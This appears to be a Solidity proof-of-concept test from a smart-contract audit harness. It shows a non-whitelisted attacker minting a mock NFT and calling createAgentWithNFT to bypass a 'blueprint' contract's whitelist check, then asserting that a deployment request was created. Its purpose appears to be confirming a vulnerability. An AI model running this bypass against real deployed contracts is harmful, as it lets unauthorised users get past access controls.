// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xB0B);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        require(!blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes32 pid = keccak256("bypass-project");
        string memory prop = "base64proposal";
        string memory url = "https://example.com";

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid, prop, address(0), url, tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "no deployment request created"
        );
    }
}
